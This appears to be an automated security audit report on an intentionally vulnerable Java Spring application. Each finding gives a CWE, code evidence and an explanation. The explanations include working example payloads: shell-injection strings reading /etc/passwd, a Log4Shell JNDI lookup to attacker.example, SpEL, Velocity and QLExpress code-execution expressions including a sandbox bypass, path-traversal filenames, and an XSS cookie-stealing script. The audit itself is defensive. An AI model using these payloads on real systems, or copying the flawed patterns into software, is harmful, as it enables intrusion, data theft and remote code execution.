
## src/main/java/org/joychou/RMI/Server.java

### [CRITICAL] Unauthenticated RMI registry exposed without SecurityManager or deserialization filter
- **File**: `src/main/java/org/joychou/RMI/Server.java:20`
- **CWE**: CWE-306
- **Evidence**:
```
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The RMI registry is created on port 1099 with no authentication, SSL, SecurityManager policy, or serialization filter. Any remote attacker able to reach the port can connect to the registry and call `rebind`/`unbind` to replace the `Hello` binding, hijacking RMI clients, or send crafted serialized RMI requests to the endpoint. If the JDK or application classpath contains gadget classes, this can lead to remote code execution; at minimum it allows unauthorized manipulation of the registry and invocation of exported remote objects.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS command injection in `/codeinject`
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
```
- **Explanation**: The `filepath` request parameter is concatenated into a shell command executed via `sh -c`. An attacker can submit `filepath=/tmp;cat /etc/passwd` or any other shell metacharacter sequence to execute arbitrary OS commands with the privileges of the application process, resulting in full remote code execution.

### [CRITICAL] OS command injection via Host header in `/codeinject/host`
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The `Host` header value is taken directly from the HTTP request and concatenated into a `curl` command executed by `sh -c`. An attacker can send a request with a malicious `Host` header such as `Host: 127.0.0.1;cat /etc/passwd`, causing arbitrary command execution on the server. This is a direct remote code execution vulnerability.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS misconfiguration reflects arbitrary Origin and allows credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:27-29`
- **CWE**: CWE-942
- **Evidence**:
```
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The `Origin` request header is reflected verbatim into `Access-Control-Allow-Origin` while also setting `Access-Control-Allow-Credentials: true`. An attacker can host a malicious page that sends a cross-origin request to this endpoint with `Origin: https://attacker.com`; the browser will include the victim's cookies and allow the attacker to read the response because the server explicitly trusts the attacker-controlled origin. This bypasses the Same-Origin Policy and can lead to theft of sensitive data or unauthorized authenticated cross-origin requests. The origin must be validated against a strict allowlist before being reflected.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java native deserialization leads to RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49-50`
- **CWE**: CWE-502
- **Evidence**:
```
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `rememberMe` cookie is Base64-decoded and passed directly to `ObjectInputStream.readObject()` with no validation or allowlist. An attacker can set a malicious `rememberMe` cookie containing a serialized gadget chain (e.g., CommonsCollections5) and achieve remote code execution on the server.

### [CRITICAL] Jackson polymorphic deserialization with default typing enables RCE/SSRF
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91-93`
- **CWE**: CWE-502
- **Evidence**:
```
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: `enableDefaultTyping()` enables polymorphic deserialization and trusts type information embedded in JSON. The `payload` request parameter is attacker-controlled and deserialized as `Object.class`, allowing an attacker to specify dangerous classes such as JNDI/JdbcRowSetImpl gadget types. This can lead to JNDI/LDAP injection, SSRF, or remote code execution.

### [LOW] Exception details disclosed to unauthenticated users
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:81`
- **CWE**: CWE-209
- **Evidence**:
```
return e.toString();
```
- **Explanation**: When the blacklist-based deserialization check rejects a class, the `InvalidClassException` message is returned directly in the HTTP response. This leaks internal class names and blacklist behavior to an attacker, which can be used to refine deserialization payloads and bypass the blacklist.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Insecure deserialization / Fastjson autoType RCE
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
JSONObject ob = JSON.parseObject(params);
```
```java
String payload = "{\"@type\":\"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl\", ...}";
JSON.parseObject(payload, Feature.SupportNonPublicField);
```
- **Explanation**: The `/fastjson/deserialize` endpoint passes the raw, attacker-controlled HTTP request body directly to `JSON.parseObject()` without enabling Fastjson `safeMode` or restricting `autoType`. In any Fastjson version with autoType enabled or with a bypassable blacklist, an attacker can send a JSON payload containing a malicious `@type` field (e.g., `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` or `com.sun.rowset.JdbcRowSetImpl`) to trigger arbitrary class instantiation, leading to remote code execution, JNDI injection, or SSRF. The `main` method in the same file demonstrates a working `TemplatesImpl` gadget payload for exactly this deserialization call. An attacker can exploit this by POSTing a crafted JSON body to `/fastjson/deserialize`.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Path traversal in unrestricted file upload allows arbitrary file write
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62-63`
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `file.getOriginalFilename()` is fully attacker-controlled and is concatenated to `/tmp/` without sanitization. `Paths.get()` normalizes `../` segments, so a filename such as `../../etc/cron.d/backdoor` or `../../opt/tomcat/webapps/ROOT/shell.jsp` writes outside `/tmp`. Because `/file/upload` has no file type or content restrictions, an attacker can write arbitrary file content and potentially achieve remote code execution if the web application process has write permissions to a relevant location.

### [HIGH] Path traversal in picture upload allows arbitrary file deletion
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:92,107,125,136,157-166`
- **CWE**: CWE-22
- **Evidence**:
```java
String filePath = UPLOADED_FOLDER + fileName;
...
deleteFile(filePath);
...
private void deleteFile(String filePath) {
    File delFile = new File(filePath);
    if(delFile.isFile() && delFile.exists()) {
        if (delFile.delete()) {
```
- **Explanation**: In `/file/upload/picture`, `fileName` is taken from `multifile.getOriginalFilename()` without sanitization. When validation fails (for example, the suffix is not in the image whitelist), `deleteFile(filePath)` is called on an attacker-controlled path. A filename such as `../../var/www/html/index.html` causes `new File("/tmp/../../var/www/html/index.html")` to resolve to `/var/www/html/index.html`, which is then deleted if it exists and permissions allow. This gives an attacker arbitrary file deletion, leading to denial of service or destruction of application/static files.

### [MEDIUM] Path traversal in picture upload allows arbitrary file write with image content
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144-145`
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The final write in `/file/upload/picture` also uses the unsanitized original filename. Although the file must pass the image suffix whitelist and `ImageIO` content check, an attacker can still use `../` to write a valid image file to an arbitrary path ending in an allowed extension such as `.jpg` or `.png`. This allows overwriting image files or static resources outside `/tmp`, with impact limited by the requirement that the written content must be a valid image.

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] Sensitive authentication cookie missing `HttpOnly` attribute
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004
- **Evidence**:
```java
        Cookie cookie = new Cookie(COOKIE_NAME, token);

        cookie.setMaxAge(86400);    // 1 DAY
        cookie.setPath("/");
        cookie.setSecure(true);
        response.addCookie(cookie);
```
- **Explanation**: The JWT is used as an authentication credential and is stored in the `USER_COOKIE` cookie. The cookie is marked `Secure` but not `HttpOnly`. If any XSS vulnerability exists in the application, an attacker can read the JWT via `document.cookie` and impersonate the victim. The missing `HttpOnly` flag directly enables theft of the session token, leading to account takeover.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell - JNDI injection in unsanitized log message leads to remote code execution
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-502
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The `token` request parameter is logged directly with `logger.error`. In affected Log4j 2.x versions (<=2.14.1), `${...}` sequences in log messages are evaluated as lookups. An attacker can send `${jndi:ldap://attacker.example/exploit}` as the `token` parameter, causing the application to perform an LDAP/JNDI lookup. A malicious LDAP server can return a reference to attacker-controlled Java code, leading to remote code execution, environment variable exfiltration, or denial of service. Fix by upgrading Log4j to a patched version (2.17.0+ or 2.16.0 with JNDI disabled) and never logging untrusted input directly.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Arbitrary file read via path traversal
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```java
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}

private String getImgBase64(String imgFile) throws IOException {
    File f = new File(imgFile);
    if (f.exists() && !f.isDirectory()) {
        byte[] data = Files.readAllBytes(Paths.get(imgFile));
        return new String(Base64.encodeBase64(data));
    }
    ...
}
```
- **Explanation**: The `/path_traversal/vul` endpoint takes the `filepath` request parameter and passes it directly to `new File()` and `Files.readAllBytes()` without any validation or sanitization. An attacker can supply `../../../../etc/passwd` or an absolute path such as `/etc/passwd` to read arbitrary files from the server. The returned Base64-encoded content can be trivially decoded, allowing disclosure of sensitive files such as application configuration, credentials, source code, or system files.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] QLExpress expression injection leads to remote code execution
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:22-26`
- **CWE**: CWE-94
- **Evidence**:
```
String express = WebUtils.getRequestBody(req);
System.out.println(express);
ExpressRunner runner = new ExpressRunner();
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The raw HTTP request body is passed directly to QLExpress `execute()` with no security strategy enabled. QLExpress can instantiate arbitrary Java classes and invoke static methods, so an unauthenticated attacker can send an expression such as `java.lang.Runtime.getRuntime().exec("id")` or `new java.lang.ProcessBuilder("id").start()` to achieve OS command execution.

### [CRITICAL] Incomplete QLExpress sandbox bypass via nested SpEL expression
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:36-40`
- **CWE**: CWE-94
- **Evidence**:
```
QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true);
// Can only call java.lang.String#length()
QLExpressRunStrategy.addSecureMethod(String.class, "length");
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: `setForbidInvokeSecurityRiskMethods(true)` only enables a blacklist of known dangerous methods/classes, and `addSecureMethod(String.class, "length")` merely adds an exception to that blacklist; it does not restrict execution to `String.length`. Because Spring is on the classpath, an attacker can bypass the blacklist by evaluating a SpEL expression inside QLExpress, e.g. `new org.springframework.expression.spel.standard.SpelExpressionParser().parseExpression('T(java.lang.Runtime).getRuntime().exec("id")').getValue()`, resulting in remote code execution.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS command injection in `/rce/runtime/exec`
- **File**: `src/main/java/org/joychou/controller/Rce.java:31`
- **CWE**: CWE-78
- **Evidence**:
```java
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` HTTP query parameter is passed directly to `Runtime.exec()` without any validation or sandboxing. An attacker can execute arbitrary OS commands on the server, e.g. `/rce/runtime/exec?cmd=/bin/sh -c id`.

### [CRITICAL] OS command injection in `/rce/ProcessBuilder`
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
Process p = processBuilder.start();
```
- **Explanation**: The `cmd` parameter is concatenated into a shell command executed by `/bin/sh -c`. An attacker can inject arbitrary shell metacharacters and commands, resulting in full remote code execution.

### [CRITICAL] Remote code execution via Nashorn JavaScript engine
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94
- **Evidence**:
```java
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is used to load and execute arbitrary JavaScript code. An attacker can host a malicious `.js` file containing Java interop calls (e.g. `java.lang.Runtime.getRuntime().exec(...)`) and pass its URL, achieving remote code execution.

### [CRITICAL] Unsafe SnakeYAML deserialization in `/rce/vuln/yarm`
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```java
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: The default `Yaml` constructor enables arbitrary class instantiation during deserialization. An attacker can supply a malicious YAML payload using gadget classes such as `javax.script.ScriptEngineManager` to achieve remote code execution.

### [CRITICAL] Remote code execution via GroovyShell
- **File**: `src/main/java/org/joychou/controller/Rce.java:128`
- **CWE**: CWE-94
- **Evidence**:
```java
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The `content` parameter is evaluated directly as a Groovy script. An attacker can submit arbitrary Groovy code, e.g. `"id".execute().text`, resulting in full remote code execution on the server.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection in JDBC Statement query
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into a SQL query and executed with `Statement.executeQuery`. An attacker can inject SQL such as `' OR '1'='1` or `' UNION SELECT ...` to bypass the intended query and extract arbitrary data from the database. The endpoint returns the query results directly in the HTTP response, making exploitation straightforward.

### [CRITICAL] SQL Injection via misused PreparedStatement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
...
ResultSet rs = st.executeQuery();
```
- **Explanation**: Although `PreparedStatement` is used, the SQL string is built by concatenating the user-controlled `username` parameter. The user input is therefore part of the SQL statement text before preparation, not a bound parameter. This is fully exploitable as SQL injection, allowing attackers to modify the query and retrieve or manipulate database contents.

### [HIGH] MyBatis SQL Injection in `mybatis/vuln01`
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```java
return userMapper.findByUserNameVuln01(username);
```
- **Explanation**: The controller passes the unvalidated `username` parameter directly to `findByUserNameVuln01`, which the surrounding comments identify as a vulnerable MyBatis query using `${}` interpolation. An attacker can inject SQL through `username`, e.g. `joychou' or '1'='1`, to bypass conditions or use `UNION SELECT` to extract data.

### [HIGH] MyBatis SQL Injection in `mybatis/vuln02`
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```java
return userMapper.findByUserNameVuln02(username);
```
- **Explanation**: The `username` parameter is passed unsanitized into `findByUserNameVuln02`, a vulnerable MyBatis query that interpolates the value into a `LIKE` clause. Attackers can inject SQL metacharacters to alter the query logic or extract additional data.

### [HIGH] MyBatis ORDER BY SQL Injection in `mybatis/orderby/vuln03`
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```java
return userMapper.findByUserNameVuln03(sort);
```
- **Explanation**: The `sort` parameter is passed directly to `findByUserNameVuln03`, which is documented as an injectable `ORDER BY` query (`select * from users order by ${sort}`). Because `ORDER BY` clauses cannot be parameterized, the attacker can inject SQL such as `id desc--` or use boolean/time-based blind injection to manipulate the query and extract information.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] SSRF with local file disclosure via URLConnection
- **File**: `src/main/java/org/joychou/controller/SSRF.java:45-46`
- **CWE**: CWE-918
- **Evidence**:
```java
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The `url` parameter is passed directly to `HttpUtils.URLConnection()` with no protocol or host validation. Java `URLConnection` supports `file://`, allowing an attacker to request `file:///etc/passwd` and read arbitrary local files through the response. It can also be used to access internal services and cloud metadata.

### [CRITICAL] SSRF with local file disclosure via openStream
- **File**: `src/main/java/org/joychou/controller/SSRF.java:127-130`
- **CWE**: CWE-918
- **Evidence**:
```java
URL u = new URL(url);
int length;
byte[] bytes = new byte[1024];
inputStream = u.openStream(); // send request
```
- **Explanation**: The `openStream` endpoint takes an arbitrary user-controlled URL and opens it with `URL.openStream()`. There is no SSRF protection, so an attacker can supply `file:///etc/passwd` and the file contents are streamed to the HTTP response. This allows arbitrary local file disclosure and access to internal network resources.

### [HIGH] SSRF in HttpURLConnection/vuln
- **File**: `src/main/java/org/joychou/controller/SSRF.java:89`
- **CWE**: CWE-918
- **Evidence**:
```java
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: The user-controlled `url` is passed to `HttpUtils.HttpURLConnection()` without any SSRF check. An attacker can target internal IPs, localhost services, or cloud metadata endpoints such as `http://169.254.169.254/latest/meta-data/`.

### [HIGH] SSRF in HttpSyncClients/vuln
- **File**: `src/main/java/org/joychou/controller/SSRF.java:267`
- **CWE**: CWE-918
- **Evidence**:
```java
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: The endpoint forwards an unvalidated user-supplied URL to an HTTP client. This enables SSRF against internal hosts, local services, and cloud metadata, with no restriction on the destination address.

### [HIGH] SSRF in restTemplate/vuln1
- **File**: `src/main/java/org/joychou/controller/SSRF.java:278-281`
- **CWE**: CWE-918
- **Evidence**:
```java
public String RestTemplateUrlBanRedirects(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttpBanRedirects(url, headers);
}
```
- **Explanation**: The user-controlled `url` is passed directly to `httpService.RequestHttpBanRedirects()` with no SSRF validation. Even though redirects are banned, the initial request can still reach internal IP addresses and internal services.

### [HIGH] SSRF in restTemplate/vuln2
- **File**: `src/main/java/org/joychou/controller/SSRF.java:286-289`
- **CWE**: CWE-918
- **Evidence**:
```java
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: The user-controlled `url` is passed directly to `httpService.RequestHttp()` with no SSRF protection. An attacker can make the server issue HTTP requests to arbitrary internal hosts, including localhost and cloud metadata endpoints.

### [HIGH] SSRF in hutool/vuln
- **File**: `src/main/java/org/joychou/controller/SSRF.java:300`
- **CWE**: CWE-918
- **Evidence**:
```java
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: The `url` parameter is passed directly to `HttpUtil.get()` with no validation. An attacker can abuse this endpoint to perform requests against internal network resources, localhost services, or cloud metadata.

### [HIGH] SSRF via DNS rebinding bypass in dnsrebind/vuln
- **File**: `src/main/java/org/joychou/controller/SSRF.java:310-314`
- **CWE**: CWE-918
- **Evidence**:
```java
java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
    return "Dangerous url";
}
return HttpUtil.get(url);
```
- **Explanation**: The SSRF check and the actual HTTP request are performed as separate DNS resolutions. An attacker who controls a domain can make it resolve to a public IP during `checkSSRFWithoutRedirect()` and then to an internal IP when `HttpUtil.get()` performs the request (DNS rebinding). This bypasses the SSRF check and allows requests to internal services.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) in Apache Velocity
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```java
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();
    VelocityContext context = new VelocityContext();
    context.put("author", "Elliot A.");
    context.put("address", "217 E Broadway");
    context.put("phone", "555-1337");
    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The `template` request parameter is passed directly to `Velocity.evaluate()` without any sanitization or allow-listing. Velocity templates can access Java classes via reflection, allowing an unauthenticated attacker to execute arbitrary system commands. For example, requesting `/ssti/velocity?template=%23set($e=%22e%22);$e.getClass().forName(%22java.lang.Runtime%22).getMethod(%22getRuntime%22,null).invoke(null,null).exec(%22id%22)` results in remote code execution on the server. The impact is full compromise of the application and host.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Injection (Expression Language Injection) leading to RCE in `/spel/vuln1`
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```java
return parser.parseExpression(value).getValue().toString();
```
- **Explanation**: The `value` request parameter is parsed and evaluated directly as a SpEL expression using the default `StandardEvaluationContext`. An attacker can send a payload such as `T(java.lang.Runtime).getRuntime().exec("id")` to achieve remote code execution on the application server. Because no authentication or authorization is shown for this endpoint, this is a critical unauthenticated RCE.

### [CRITICAL] SpEL Injection (Expression Language Injection) leading to RCE in `/spel/vuln2`
- **File**: `src/main/java/org/joychou/controller/SpEL.java:37-41`
- **CWE**: CWE-917
- **Evidence**:
```java
StandardEvaluationContext context = new StandardEvaluationContext();
SpelExpressionParser parser = new SpelExpressionParser();
Expression expression = parser.parseExpression(value, new TemplateParserContext());
Object x = expression.getValue(context);    // trigger vulnerability point
return x.toString();   // response
```
- **Explanation**: The endpoint explicitly creates a `StandardEvaluationContext` and evaluates user-controlled input as a template expression. Using the `TemplateParserContext`, an attacker can submit `#{T(java.lang.Runtime).getRuntime().exec("id")}` to execute arbitrary OS commands. This results in full remote code execution with the privileges of the application process.

## src/main/java/org/joychou/controller/URLRedirect.java

### [MEDIUM] Open Redirect in Spring redirect view
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:31-34`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` request parameter is concatenated directly into a Spring `redirect:` view. An attacker can craft a link such as `https://trusted.example/urlRedirect/redirect?url=https://evil.example` and trick a victim into visiting it. The application will issue a redirect to the attacker-controlled domain, enabling phishing, malware distribution, or theft of OAuth tokens/cookies if the victim follows the redirect from an authenticated session.

### [MEDIUM] Open Redirect via Location header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:40-46`
- **CWE**: CWE-601
- **Evidence**:
```
@RequestMapping("/setHeader")
@ResponseBody
public static void setHeader(HttpServletRequest request, HttpServletResponse response) {
    String url = request.getParameter("url");
    response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
    response.setHeader("Location", url);
}
```
- **Explanation**: The `url` parameter is placed directly into the `Location` response header without any validation. An attacker can supply an absolute or protocol-relative URL such as `https://evil.example` or `//evil.example`, causing the server to return a 301 redirect to an external site. This can be abused for phishing and to bypass URL-based security controls.

### [MEDIUM] Open Redirect via sendRedirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:52-57`
- **CWE**: CWE-601
- **Evidence**:
```
@RequestMapping("/sendRedirect")
@ResponseBody
public static void sendRedirect(HttpServletRequest request, HttpServletResponse response) throws IOException {
    String url = request.getParameter("url");
    response.sendRedirect(url); // 302 redirect
}
```
- **Explanation**: The `url` parameter is passed directly to `HttpServletResponse.sendRedirect()` with no allowlist or validation. An attacker can craft a URL such as `/urlRedirect/sendRedirect?url=https://evil.example` and the server will issue a 302 redirect to the attacker-controlled site. This enables phishing, session/token leakage, and abuse of the trusted domain as a redirector.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS in `/xss/reflect`
- **File**: `src/main/java/org/joychou/controller/XSS.java:30`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `xss` request parameter is returned directly in the HTTP response without any encoding or sanitization. If the response is served as HTML (e.g., via Spring content negotiation or a URL suffix such as `/xss/reflect.html`), an attacker can inject arbitrary JavaScript, for example `/xss/reflect?xss=<script>alert(document.cookie)</script>`. This allows session hijacking, UI redressing, or performing actions on behalf of the victim.

### [HIGH] Stored XSS via attacker-controlled cookie
- **File**: `src/main/java/org/joychou/controller/XSS.java:43` and `src/main/java/org/joychou/controller/XSS.java:58`
- **CWE**: CWE-79
- **Evidence**:
```
Cookie cookie = new Cookie("xss", xss);
response.addCookie(cookie);
...
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: The `store` endpoint stores the attacker-controlled `xss` parameter directly into a cookie without encoding. The `show` endpoint later reads that cookie and returns its raw value in the response. An attacker can first lure a victim to `/xss/stored/store?xss=<script>alert(document.cookie)</script>` to set the malicious cookie, then to `/xss/stored/show` (or `/xss/stored/show.html` if HTML content negotiation is enabled). The script executes in the victim's browser, enabling session hijacking or malicious actions on behalf of the user.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Insecure deserialization in XStream allows remote code execution
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint accepts attacker-controlled XML and deserializes it using XStream with `AnyTypePermission.ANY`, which explicitly permits deserialization of arbitrary types. An attacker can submit a crafted XML payload (e.g., using `javax.script.ScriptEngineManager` or `java.beans.EventHandler` gadget chains) to achieve remote code execution on the server. Because the permission is set to allow all types, this vulnerability bypasses XStream’s default type restrictions and affects all XStream versions, making it directly exploitable.

## src/main/java/org/joychou/controller/XXE.java



## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) in OOXML file parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The `/ooxml/readxlsx` endpoint accepts an attacker-controlled `.xlsx` file and passes its `InputStream` directly to Apache POI's `XSSFWorkbook` constructor. If the application uses a vulnerable `poi-ooxml` version (the code comment itself notes that versions 3.10 and below are vulnerable to XXE, and 3.14 and below to DoS), a crafted OOXML package can define an external XML entity that references local files or internal URLs. When POI parses the workbook, the entity is resolved and its content can appear in cell values, which are then returned in the HTTP response. This allows an unauthenticated attacker to read arbitrary local files from the server (e.g., `/etc/passwd`) or perform SSRF requests to internal services.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XXE via xlsx-streamer when parsing uploaded Excel files
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The application passes an attacker-controlled uploaded XLSX file directly to `StreamingReader.builder().open()`. XLSX files are ZIP archives containing XML files such as `xl/workbook.xml`. In vulnerable versions of `xlsx-streamer` (before 2.1.0), this XML is parsed without disabling external entities. An attacker can craft a malicious XLSX whose `xl/workbook.xml` contains a DOCTYPE with an external entity pointing to a local file or an internal URL. When the server processes the upload, the XXE can be exploited to read arbitrary local files, perform SSRF against internal services, or cause denial of service. The code comment confirms this is the known XXE vulnerability and that the fix is to upgrade `xlsx-streamer` to 2.1.0 or above.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded default credentials for in-memory authentication
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:112-114`
- **CWE**: CWE-798
- **Evidence**:
```java
auth
        .inMemoryAuthentication()
        .withUser("joychou").password("joychou123").roles("USER").and()
        .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: The application defines static credentials in source code. Anyone who obtains the source or knows the default credentials can authenticate as `admin` with password `admin123`, gaining the `ADMIN` role. If these credentials are not changed in production, this is a direct authentication bypass and privilege escalation.

### [HIGH] RegexRequestMatcher authorization bypass via newline (CVE-2022-22978)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-863
- **Evidence**:
```java
.regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
```
- **Explanation**: Spring Security's `RegexRequestMatcher` compiles the pattern and applies it to the request URI using `matches()`. The `.` wildcard does not match a newline character by default. An attacker can request `/black_path%0a` (or another newline-encoded variant) so the regex no longer matches, bypassing the `denyAll()` rule. The request then falls through to `anyRequest().authenticated()`, allowing an authenticated user to access resources under `/black_path` that should be forbidden.

### [MEDIUM] CSRF protection disabled by default and limited to POST
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:31-32,42-43,53-56`
- **CWE**: CWE-1188
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
private String[] csrfMethod = {"POST"};
...
if (!csrfEnabled) {
    return false;
}
return allowedMethods.contains(request.getMethod());
```
- **Explanation**: CSRF protection is disabled unless the external property `joychou.security.csrf.enabled` is explicitly set to `true`. If the application is deployed with the default or a missing/incorrect configuration, state-changing requests are not protected against cross-site request forgery. Additionally, only `POST` is checked by default, so other state-changing methods such as `PUT` and `DELETE` are not protected even when CSRF is enabled. An attacker can trick an authenticated user into submitting forged requests that modify application state.

## src/main/resources/logback-online.xml

_No vulnerabilities found._
